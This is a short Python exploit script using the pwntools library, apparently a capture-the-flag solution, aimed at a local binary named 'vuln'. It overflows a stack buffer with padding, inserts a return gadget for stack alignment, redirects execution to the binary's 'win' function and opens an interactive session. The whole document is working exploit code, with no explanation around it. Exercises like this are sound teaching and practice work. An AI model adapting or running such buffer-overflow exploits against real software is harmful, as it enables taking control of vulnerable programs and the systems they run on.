from pwn import *
p = process('./vuln')
e = ELF('./vuln')
win = e.symbols['win']
ret = 0x000000000040101a
payload = b'a' * 0x30 + b'b' * 8 + p64(ret)+ p64(win)
p.sendlineafter(b':', payload)
p.interactive()